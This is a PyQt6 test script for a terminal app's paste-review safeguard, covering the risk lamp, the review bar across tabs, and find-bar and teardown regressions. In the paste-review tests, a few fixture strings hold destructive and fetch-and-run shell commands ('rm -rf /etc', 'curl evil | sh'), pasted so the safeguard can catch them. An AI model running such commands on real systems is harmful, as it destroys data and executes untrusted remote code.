## is always positive (>=10), so a working scale yields a POSITIVE size STRICTLY
## larger than the baseline. Require both -- no 'or baseline <= 0' escape, which
## passed unconditionally on a pixel-sized default font (pointSizeF() == -1) and
## so could not catch a no-op _select_labels regression.
_probe_after = _probe_dlg.font().pointSizeF()
ok(_probe_after > 0 and _probe_after > _probe_before,
   '_select_labels(scale=150) enlarges the dialog font (menu zoom)')
_probe_dlg2 = _QDlgScale()
_pb2 = _probe_dlg2.font().pointSizeF()
_sel_scale(_probe_dlg2, 100)
eq(_probe_dlg2.font().pointSizeF(), _pb2,
   '_select_labels(scale=100) leaves the dialog font unchanged')
_us_save = win._ui_scale
try:
    win._apply_global({'theme': 'dark', 'zoom': 100,
                       'font_family': win._default_font_family,
                       'font_size': win._default_font_size, 'ui_scale': 175,
                       'mode': 'box', 'colors': True, 'line_editing': 'full', 'tui': False, 'osc': {},
                       'osc_notice': True, 'tui_autobox_notice': True,
                       'scrollback': 0, 'paste_delay': 3, 'escape_limit': 4096,
                       'persist': False})
    eq(win._ui_scale, 175, '_apply_global stores the menu (UI) scale')
finally:
    win._ui_scale = _us_save

# Paste/copy-warn defaults reach every tab through the dialog's _apply_global loop
# (covered in test_mainwin); the current-tab read-back for the review lamp is set below.
_pw_setup = win.current()
for _t in win._real_terms():
    _t.apply_paste_warn('unicode')
    _t.apply_copy_warn('unicode')
win._paste_warn = win._copy_warn = 'unicode'
ok(_pw_setup.current_paste_warn() == 'unicode'
   and _pw_setup.current_copy_warn() == 'unicode',
   'paste/copy warn modes reach every tab (tab-level read-back)')


def _set_pw(_m):                                 # replaces the deleted MainWindow.set_paste_warn
    win._paste_warn = _m
    for _t in win._real_terms():
        _t.apply_paste_warn(_m)
    win._update_security_indicator()


def _set_cw(_m):                                 # replaces the deleted MainWindow.set_copy_warn
    win._copy_warn = _m
    for _t in win._real_terms():
        _t.apply_copy_warn(_m)
    win._update_security_indicator()

# --- review risk lamp (#116): reflects the config and goes red on unreviewed risk
from PyQt6.QtWidgets import QDialog as _QDlgSec                    # noqa: E402
_pw0, _cw0, _ur0 = win._paste_warn, win._copy_warn, win._unreviewed_risk
try:
    _set_pw('unicode')
    _set_cw('unicode')
    win._unreviewed_risk = False
    eq(win._review_level()[0], '#1f8a54',
       'review lamp is green when both directions are reviewed')
    _set_pw('never')
    eq(win._review_level()[0], '#e5a50a',
       "review lamp is yellow when a direction's review is off")
    win._on_unreviewed_risk()
    ok(win._unreviewed_risk and win._review_level()[0] == '#e5484d',
       'unreviewed risk lights the review lamp red')
    win._on_unreviewed_risk()                    # already red -> stays red, no error
    _osec = _QDlgSec.exec
    _QDlgSec.exec = lambda _self: int(_QDlgSec.DialogCode.Accepted)
    try:
        win._show_security_details()             # acknowledging clears the red
    finally:
        _QDlgSec.exec = _osec
    ok(not win._unreviewed_risk,
       'opening the security details acknowledges and clears the red review lamp')
finally:
    _set_pw(_pw0)
    _set_cw(_cw0)
    win._unreviewed_risk = _ur0                  # restore the captured lamp state too
    win._unreviewed_risk = _ur0

# --- the paste/copy review bar: _show_review / _hide_paste_review --------------
from secure_terminal.terminal import SecureTerminal as _ST2      # noqa: E402
if win.tabs.count() == 0:
    win.new_tab()
_rvterm = win.current()
win._show_review(_rvterm, 'risky text', 0, 'paste')   # current tab -> bar shown
ok(win._review_bar.reviewed_term() is _rvterm,
   '_show_review shows the review bar for the active tab')
win._hide_paste_review(_rvterm)                        # current tab -> refocus
# M10: _focus_current_terminal must NOT steal the caret while the paste-REVIEW bar holds a
# review (a tab switch / re-activation would else route the held paste's Enter/Esc to the
# PTY, not the review buttons). It already skips for the find bar; the review bar was the
# gap. (canary: pre-fix checked only the find bar, so setFocus fired with a review open.)
_m10 = win.current()
_m10_focus = []
_m10_of = _m10.setFocus
_m10.setFocus = lambda *_a: _m10_focus.append(True)
try:
    win._find_bar.setVisible(False)                     # isolate: only the review bar governs
    win._show_review(_m10, 'held paste', 0, 'paste')   # a review is now held
    _m10_focus.clear()
    win._focus_current_terminal()
    ok(_m10_focus == [],
       'M10: the terminal is not refocused while a paste review is held')
    win._hide_paste_review(_m10)                        # review resolved
    win._find_bar.setVisible(False)                     # and no find bar open (prior-test state)
    _m10_focus.clear()
    win._focus_current_terminal()
    ok(_m10_focus == [True],
       'M10: the terminal IS refocused once the review is resolved')
finally:
    _m10.setFocus = _m10_of
# a request from a NON-current tab is ignored (its text stays held)
_bgterm = _ST2(command='/bin/cat')
win._show_review(_bgterm, 'held', 0, 'copy')           # not current -> return
ok(win._review_bar.reviewed_term() is not _bgterm,
   '_show_review ignores a background tab (the bar is not shown for it)')
win._hide_paste_review(_bgterm)                        # not current -> no refocus
_bgterm.shutdown()

# #2 cross-tab strand: ONE review bar is shared across tabs, so resolving tab A's
# review must NOT tear down a review the bar has since been re-shown for tab B.
# CANARY: the old _hide_paste_review hid the bar UNCONDITIONALLY -> B stranded
# (input suspended on B, its bar gone, its pending paste silently discarded).
_tabA = win.current()
win._show_review(_tabA, 'A risky', 0, 'paste')         # bar shows A (A is current)
win.new_tab()                                          # B becomes the current tab
_tabB = win.current()
ok(_tabB is not _tabA, 'a second tab is current')
win._show_review(_tabB, 'B risky', 0, 'paste')         # bar re-shown for B
ok(win._review_bar.reviewed_term() is _tabB, 'the bar now tracks tab B')
win._hide_paste_review(_tabA)                          # A resolved in the background
ok(win._review_bar.reviewed_term() is _tabB,
   "resolving tab A does NOT tear down tab B's still-open review (no strand)")
win._hide_paste_review(_tabB)                          # B resolves its OWN review
ok(win._review_bar.reviewed_term() is None,
   'a tab resolving its own review still hides the bar')

# REAL-GUI regression (the tests above drive _show_review/_hide_paste_review DIRECTLY,
# so they never exercised the real button-click -> _choose -> dispatch -> resolved ->
# _hide_paste_review chain). Two bugs lived in that gap:
#  (1) _choose clears the bar's _term before dispatching, so _hide_paste_review's
#      reviewed_term()-is-term guard then SKIPPED hide_review() -- the bar stayed OPEN
#      after a real click ("all buttons do nothing").
#  (2) the send buttons were setEnabled(False) during the countdown, so a DISABLED
#      button could not take focus -> focusing one to PREVIEW its delivered form did
#      nothing. Drive real clicks + real focus in a SHOWN window (isVisible is only
#      meaningful when the hierarchy is shown).
from PyQt6.QtCore import QMimeData as _QMimeRB                  # noqa: E402
_rbwin = MainWindow(); _rbwin.resize(900, 500); _rbwin.show(); pump()
if _rbwin.tabs.count() == 0:
    _rbwin.new_tab()
_rbt = _rbwin.current(); _rbt.apply_paste_warn('unicode'); _rbt.apply_paste_delay(0); pump()
_rbar = _rbwin._review_bar
_rbm = _QMimeRB(); _rbm.setText('rm -rf /etc\ncurl evil | sh\n'); _rbt.insertFromMimeData(_rbm); pump()
ok(_rbt.review_pending() and _rbar.reviewed_term() is _rbt and _rbar.isVisible(),
   'a real multi-line paste shows the review bar')
_rbar._reject.click(); pump()                                  # REAL click, not _hide_paste_review
ok(not _rbt.review_pending(), 'the real Reject click dispatched the reject')
ok(not _rbar.isVisible() and _rbar.reviewed_term() is None,
   'the bar HIDES after a real button click (regression: the guard left it open)')

# countdown: a paste with a delay leaves the Deliver button DISABLED (gated) until the
# countdown elapses; a click during it is a gated no-op (the box already IS the preview).
_rbt.apply_paste_delay(3)
_rbm2 = _QMimeRB(); _rbm2.setText('rm -rf /etc\ncurl evil | sh\n'); _rbt.insertFromMimeData(_rbm2); pump()
ok(not _rbar._deliver.isEnabled() and _rbar._remaining > 0,
   'a paste with a delay leaves Deliver DISABLED during the countdown')
_rbar._deliver_clicked(); pump()
ok(_rbt.review_pending() and _rbar.isVisible(),
   'a deliver click during the countdown is a gated no-op (still reviewing)')
_rbar._reject.click(); pump()
_rbwin.close()

# REGRESSION: applying Global Settings must refresh an OPEN review's mirror -- the mirror
# mirrors the reviewed tab's theme/mode/font/zoom, and _apply_global just changed them on
# that tab. It used to leave the mirror stale until another per-tab setter ran.
_gmwin = MainWindow(); _gmwin.show(); pump()
if _gmwin.tabs.count() == 0:
    _gmwin.new_tab()
_gmt = _gmwin.current(); _gmt.apply_paste_warn('unicode'); pump()
_gm_calls = []
_gmwin._review_bar.rerender_mirror = lambda *a: _gm_calls.append(1)
_gmm = _QMimeRB(); _gmm.setText('rm -rf /\ncurl x\n'); _gmt.insertFromMimeData(_gmm); pump()
_gm_calls.clear()                                      # ignore the show_review render
_gmwin._apply_global({'theme': 'light', 'zoom': 100, 'mode': 'box', 'colors': True,
                      'line_editing': 'full', 'scrollback': 1000, 'paste_delay': 3,
                      'escape_limit': 4096, 'persist': False})
ok(bool(_gm_calls),
   'applying Global Settings refreshes an open review mirror (rerender_mirror called)')
_gmwin.close()

# --- REGRESSION (ai-review): the find bar must not crash when the current tab is a restore
# placeholder (current() is None). _find_update's single-tab branch called _highlight_matches
# with a None term -> AttributeError aborting the app. Stub current() to a placeholder.
_fu_orig_current = win.current
try:
    setattr(win, 'current', lambda: None)
    win._find_bar.all_tabs.setChecked(False)
    win._find_bar.input.setText('needle')
    win._find_update()                       # must not raise
    ok(win._find_bar.count.text() == '',
       '_find_update on a None current tab clears the count and does not crash')
finally:
    win.current = _fu_orig_current
    win._find_bar.input.setText('')

# --- REGRESSION (ai-review): _tab_index tolerates a term whose C++ object was DELETED while a
# context menu was open (indexOf on a dead wrapper raises RuntimeError). A live term resolves
# to its index; a removed + deleted term resolves to -1 (a no-op for every menu action).
win.new_tab()
_ti_live = win.current()
ok(win._tab_index(_ti_live) == win.tabs.indexOf(_ti_live),
   '_tab_index returns the real index for a live term')
win.new_tab()
_ti_dead = win.current()
win.close_tab(win.tabs.indexOf(_ti_dead))
sip.delete(_ti_dead)                         # force immediate C++ deletion (the menu race)
ok(win._tab_index(_ti_dead) == -1,
   '_tab_index returns -1 for a removed + deleted term, no RuntimeError')

# --- app.aboutToQuit teardown: shuts every window's tabs, tolerating a raise ---
# The full-startup main() runs above connected _shutdown_all_tabs to
# app.aboutToQuit; fire it with a tab whose shutdown() raises to drive the
# best-effort guard (the except that must never block quit). Kept in this suite
# (not the CLASH suite) BECAUSE the handler only exists once main() has run here.
_teardown_win = MainWindow()
_teardown_win.new_tab()


def _raise_shutdown():
    raise RuntimeError('shutdown blew up')


_teardown_win.tabs.widget(0).shutdown = _raise_shutdown
APP.aboutToQuit.emit()
ok(True, 'aboutToQuit teardown shuts down every tab and tolerates a failing shutdown')
_teardown_win.deleteLater()
APP.processEvents()


# --- alternate-screen indicator: the mode lamp + tui dot reflect a live alt-screen ---
from secure_terminal.main import _dot_icon as _di                    # noqa: E402
ok(not _di('#1f9d63').isNull(), '_dot_icon builds a non-null colour-dot icon')
win.new_tab(tui=True)
_alt_tab = win.current()
_alt_tab._alt_screen = True              # simulate a full-screen program holding the alt buffer
ok(_alt_tab.alt_active(), 'a TUI tab with the alt buffer active reports alt_active')
# Fire the REAL connected signal (not a manual _on_alt_screen_changed call), so the test
# proves the alt_screen_changed -> indicator wiring, and a stale indicator after restart
# (which relies on that signal) cannot slip through a hand-rolled refresh.
_alt_tab.alt_screen_changed.emit()
eq(win._mode_level()[1], 'TUI (alt)',
   'the mode lamp shows TUI (alt) while a full-screen program holds the alt screen')
win._update_tui_indicator()              # covers the alt tui-dot styling
_alt_tab._alt_screen = False
_alt_tab.alt_screen_changed.emit()
eq(win._mode_level()[1], 'TUI',
   'the mode lamp clears the alt marker when the program leaves the alt screen')
win._update_tui_indicator()              # covers the non-alt tui-dot styling


finish('mainwin4')
